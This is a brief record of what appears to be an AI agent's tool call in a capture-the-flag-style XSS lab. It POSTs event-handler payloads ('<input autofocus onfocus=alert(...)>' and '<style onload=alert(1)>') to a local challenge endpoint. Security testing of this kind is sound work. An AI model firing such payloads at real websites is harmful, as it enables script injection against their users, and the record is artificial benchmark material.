# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"solution":"\u003cinput autofocus onfocus=alert(\"XSS\")\u003e \u003cstyle onload=alert(1)\u003e\u003c/style\u003e"},"method":"POST","save-packet":true,"url":"http://127.0.0.1:32771/xss25"},"identifier":"test_onfocus_payload"}
```

